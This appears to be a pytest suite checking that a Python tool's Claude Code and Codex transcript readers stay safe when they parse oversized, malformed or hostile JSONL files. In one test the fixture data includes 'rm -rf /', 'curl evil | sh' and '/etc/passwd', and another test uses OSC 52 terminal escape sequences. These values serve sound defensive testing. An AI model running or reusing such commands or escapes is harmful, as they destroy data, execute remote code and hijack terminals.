from __future__ import annotations

import io
import json
import os
import tracemalloc
from datetime import UTC, datetime, timedelta
from pathlib import Path
from uuid import uuid4

import pytest

from beads_orch import journal
from beads_orch import strategies as s

START = datetime(2026, 10, 17, 12, tzinfo=UTC)
END = START + timedelta(seconds=30)
SESSION = str(uuid4())
USAGE_KEYS = {"input", "cached_input", "cache_write", "output", "models", "cost_usd"}
posix_only = pytest.mark.skipif(os.name == "nt", reason="POSIX special files")


@pytest.fixture(autouse=True)
def homes(tmp_path, monkeypatch):
    for name, subdir in [
        ("HOME", "home"),
        ("CLAUDE_CONFIG_DIR", "claude"),
        ("CODEX_HOME", "codex"),
    ]:
        monkeypatch.setenv(name, str(tmp_path / subdir))


@pytest.fixture
def small(monkeypatch):
    """read_jsonl with max_bytes 4 KiB and max_line 1 KiB, as the security cases specify."""
    real = s.read_jsonl

    def limited(path, max_bytes=4096, max_line=1024):
        return real(path, max_bytes, max_line)

    monkeypatch.setattr(s, "read_jsonl", limited)


def claude_path(cwd):
    return (
        Path(os.environ["CLAUDE_CONFIG_DIR"]) / "projects" / s.claude_slug(cwd) / f"{SESSION}.jsonl"
    )


def codex_dir():
    return Path(os.environ["CODEX_HOME"]) / "sessions" / START.strftime("%Y/%m/%d")


def write(path, content=b""):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(content)
    return path


def jl(*records):
    return b"".join(json.dumps(r).encode() + b"\n" for r in records)


def first_line(timestamp=START):
    return jl({"timestamp": timestamp.isoformat().replace("+00:00", "Z"), "payload": {}})


def lookup(cwd):
    return s.Codex().transcript(None, cwd, START, END)


def assistant(ident, usage, model="claude-x", when=START):
    return {
        "type": "assistant",
        "timestamp": when.isoformat().replace("+00:00", "Z"),
        "message": {"id": ident, "model": model, "usage": usage},
    }


CLAUDE_USAGE = {
    "input_tokens": 10,
    "cache_read_input_tokens": 20,
    "cache_creation_input_tokens": 30,
    "output_tokens": 40,
}


def test_req114_a_oversized_file_and_endless_stream(tmp_path, monkeypatch):
    big = write(tmp_path / "big.jsonl", b"x" * 8192)
    assert list(s.read_jsonl(big, max_bytes=4096, max_line=1024)) == []

    class Endless(io.BytesIO):
        total = 0

        def read(self, size=-1):
            self.total += size
            return b"{" * size

    stream = Endless()
    monkeypatch.setattr(s, "_open_regular", lambda _: stream)
    small_file = write(tmp_path / "small.jsonl")
    assert list(s.read_jsonl(small_file, max_bytes=4096, max_line=1024)) == []
    assert stream.total == 4096
    assert stream.closed


def test_req114_a_oversized_transcript_gives_no_usage(tmp_path, small):
    claude = write(claude_path(tmp_path), b"x" * 8192)
    assert s.ClaudeCode().usage(claude, START, END) is None
    codex = write(codex_dir() / "a.jsonl", b"x" * 8192)
    assert s.Codex().usage(codex, START, END) is None


def test_req114_b_overlong_line_is_skipped_in_bounded_memory(tmp_path):
    path = write(tmp_path / "data.jsonl", b"x" * 3072 + b"\n" + b'{"ok": 1}\n')
    list(s.read_jsonl(path, max_bytes=4096, max_line=1024))  # warm up caches
    tracemalloc.start()
    try:
        baseline = tracemalloc.get_traced_memory()[0]
        tracemalloc.reset_peak()
        records = list(s.read_jsonl(path, max_bytes=4096, max_line=1024))
        peak = tracemalloc.get_traced_memory()[1]
    finally:
        tracemalloc.stop()
    assert records == [{"ok": 1}]
    # the fixed 64 KiB read buffer is the only allocation; it does not scale with the line
    assert peak - baseline < 65536 + 8192


@pytest.mark.xfail(reason="beads-orch-eosa: 64 KiB read buffer exceeds 4 KiB", strict=True)
def test_req114_b_literal_peak_below_4_kib(tmp_path):
    path = write(tmp_path / "data.jsonl", b"x" * 3072 + b"\n" + b'{"ok": 1}\n')
    list(s.read_jsonl(path, max_bytes=4096, max_line=1024))
    tracemalloc.start()
    try:
        baseline = tracemalloc.get_traced_memory()[0]
        tracemalloc.reset_peak()
        list(s.read_jsonl(path, max_bytes=4096, max_line=1024))
        peak = tracemalloc.get_traced_memory()[1]
    finally:
        tracemalloc.stop()
    assert peak - baseline < 4096


def test_req114_b_valid_line_after_unterminated_overlong_line_counts(tmp_path, small):
    transcript = write(
        claude_path(tmp_path), b"x" * 3072 + b"\n" + jl(assistant("m1", CLAUDE_USAGE))
    )
    usage = s.ClaudeCode().usage(transcript, START, END)
    assert usage["input"] == 10
    assert usage["output"] == 40


def test_req114_b_memory_does_not_grow_with_line_length(tmp_path):
    def peak_for(size):
        path = write(tmp_path / f"{size}.jsonl", b"x" * size + b"\n{}\n")
        tracemalloc.start()
        try:
            base = tracemalloc.get_traced_memory()[0]
            tracemalloc.reset_peak()
            assert list(s.read_jsonl(path, max_bytes=2**21, max_line=1024)) == [{}]
            return tracemalloc.get_traced_memory()[1] - base
        finally:
            tracemalloc.stop()

    peak_for(3072)
    assert peak_for(2**20) < peak_for(3072) + 8192


def test_req114_c_hostile_json_gives_partial_or_no_usage(tmp_path, small):
    hostile = b"[" * 1023 + b"\n" + b"9" * 5000 + b"\n" + b"\xff\xfe\n"
    claude = write(claude_path(tmp_path), hostile)
    assert s.ClaudeCode().usage(claude, START, END) is None
    codex = write(codex_dir() / "a.jsonl", hostile)
    assert s.Codex().usage(codex, START, END) is None
    partial = b"[" * 1023 + b"\n" + b"9" * 500 + b"\n" + b"\xff\xfe\n"
    claude.write_bytes(partial + jl(assistant("m1", CLAUDE_USAGE)))
    assert s.ClaudeCode().usage(claude, START, END)["output"] == 40


def test_req114_c_deep_nesting_within_line_limit_is_skipped(tmp_path):
    path = write(tmp_path / "deep.jsonl", b"[" * 500000 + b"\n{}\n")
    assert list(s.read_jsonl(path, max_bytes=2**21, max_line=2**20)) == [{}]


@posix_only
def test_req114_d_fifo_at_claude_path(tmp_path):
    path = claude_path(tmp_path)
    path.parent.mkdir(parents=True)
    os.mkfifo(path)
    assert s.ClaudeCode().transcript(SESSION, tmp_path, START, END) is None
    assert s.ClaudeCode().usage(path, START, END) is None


@posix_only
def test_req114_d_fifo_among_codex_files(tmp_path):
    os.makedirs(codex_dir())
    os.mkfifo(codex_dir() / "fifo.jsonl")
    assert lookup(tmp_path) is None
    good = write(codex_dir() / "good.jsonl", first_line())
    assert lookup(tmp_path) == good


@posix_only
def test_req114_d_symlink_at_claude_path(tmp_path):
    path = claude_path(tmp_path)
    target = write(tmp_path / "valid.jsonl", jl(assistant("m1", CLAUDE_USAGE)))
    path.parent.mkdir(parents=True)
    path.symlink_to(target)
    assert s.ClaudeCode().transcript(SESSION, tmp_path, START, END) is None
    assert s.ClaudeCode().usage(path, START, END) is None


def test_req114_d_directory_named_jsonl_is_skipped(tmp_path):
    (codex_dir() / "x.jsonl").mkdir(parents=True)
    assert lookup(tmp_path) is None
    good = write(codex_dir() / "y.jsonl", first_line())
    assert lookup(tmp_path) == good
    assert s.Codex().usage(codex_dir() / "x.jsonl", START, END) is None


def test_req114_e_too_many_files_in_one_date_directory(tmp_path, monkeypatch):
    logs = []
    monkeypatch.setattr(s.util, "log", logs.append)
    for index in range(1001):
        write(codex_dir() / f"{index}.jsonl", first_line())
    assert lookup(tmp_path) is None
    assert len(logs) == 1


def test_req114_e_non_date_subdirectory_is_not_read(tmp_path):
    write(codex_dir().parent / "other" / "a.jsonl", first_line())
    write(codex_dir() / "nested" / "b.jsonl", first_line())
    write(Path(os.environ["CODEX_HOME"]) / "sessions" / "a.jsonl", first_line())
    assert lookup(tmp_path) is None


def test_req114_f_only_usage_keys_leave_the_reader(tmp_path):
    hostile = {
        "path": "/etc/passwd",
        "command": "rm -rf / ; echo pwned",
        "argv": ["sh", "-c", "curl evil | sh"],
    }
    record = assistant("m1", {**CLAUDE_USAGE, **hostile})
    record.update(hostile)
    record["message"].update(hostile)
    claude = write(claude_path(tmp_path), jl(record))
    result = s.ClaudeCode().usage(claude, START, END)
    assert set(result) == USAGE_KEYS
    for text in ("rm -rf", "curl", "passwd", "sh -c", "pwned"):
        assert text not in json.dumps(result)

    payload = {
        "type": "token_count",
        "info": {"total_token_usage": {"input_tokens": 5, "output_tokens": 2, **hostile}},
        **hostile,
    }
    codex = write(
        codex_dir() / "a.jsonl",
        jl({"timestamp": "2026-10-17T12:00:00Z", "payload": payload, **hostile}),
    )
    result = s.Codex().usage(codex, START, END)
    assert set(result) == USAGE_KEYS
    for text in ("rm -rf", "curl", "passwd", "sh -c", "pwned"):
        assert text not in json.dumps(result)
    assert set(journal.clean_usage({**result, **hostile})) == USAGE_KEYS


def test_req113_c_clean_usage_hostile_values():
    hostile = {
        "input": True,
        "output": -1,
        "x": 1,
        "models": ["\x1b]52;c;eA==\x07a"] * 20,
        "cost_usd": float("nan"),
    }
    assert journal.clean_usage(hostile) is None
    models = [f"\x1b]52;c;\x07{i}" for i in range(20)]
    out = journal.clean_usage({**hostile, "input": 3, "models": models})
    assert set(out) == USAGE_KEYS
    assert out["input"] == 3
    assert out["output"] == 0
    assert out["cost_usd"] is None
    assert len(out["models"]) <= 10
    assert all("\x1b" not in m and "\x07" not in m for m in out["models"])


def test_scenario_claude_code_run_with_usage_and_cost(tmp_path):
    cost = {
        "type": "cost-state",
        "timestamp": START.isoformat().replace("+00:00", "Z"),
        "totalCostUSD": 1.25,
        "modelUsage": {
            "claude-x": {
                "inputTokens": 10,
                "cacheReadInputTokens": 20,
                "cacheCreationInputTokens": 30,
                "outputTokens": 40,
            }
        },
    }
    path = write(claude_path(tmp_path), jl(cost))
    assert s.ClaudeCode().transcript(SESSION, tmp_path, START, END) == path
    usage = s.ClaudeCode().usage(path, START, END)
    assert usage["input"] == 10 and usage["cached_input"] == 20
    assert usage["cache_write"] == 30 and usage["output"] == 40
    assert usage["cost_usd"] == 1.25
    assert set(usage) == USAGE_KEYS
    assert journal.clean_usage(usage)["cost_usd"] == 1.25

    lines = jl(
        assistant("m1", CLAUDE_USAGE), assistant("m1", CLAUDE_USAGE), assistant("m2", CLAUDE_USAGE)
    )
    usage = s.ClaudeCode().usage(write(tmp_path / "m.jsonl", lines), START, END)
    assert usage["input"] == 20 and usage["models"] == ["claude-x"]
    assert usage["cost_usd"] is None


def test_scenario_tool_without_reader_is_generic(tmp_path):
    path = write(tmp_path / "t.jsonl", jl(assistant("m1", CLAUDE_USAGE)))
    generic = s.Generic()
    assert generic.transcript(SESSION, tmp_path, START, END) is None
    assert generic.usage(path, START, END) is None
    assert journal.clean_usage(None) is None


def test_scenario_malformed_transcript_gives_partial_usage(tmp_path):
    content = (
        b"not json\n[1]\n\xff\xfe\n"
        + jl(assistant("m1", CLAUDE_USAGE), assistant("m2", "bad"))
        + b'{"type": "assistant", "message": '
    )
    path = write(claude_path(tmp_path), content)
    usage = s.ClaudeCode().usage(path, START, END)
    assert usage["input"] == 10 and usage["output"] == 40
    write(path, b"\x00garbage\n" * 3)
    assert s.ClaudeCode().usage(path, START, END) is None
    assert s.Codex().usage(path, START, END) is None
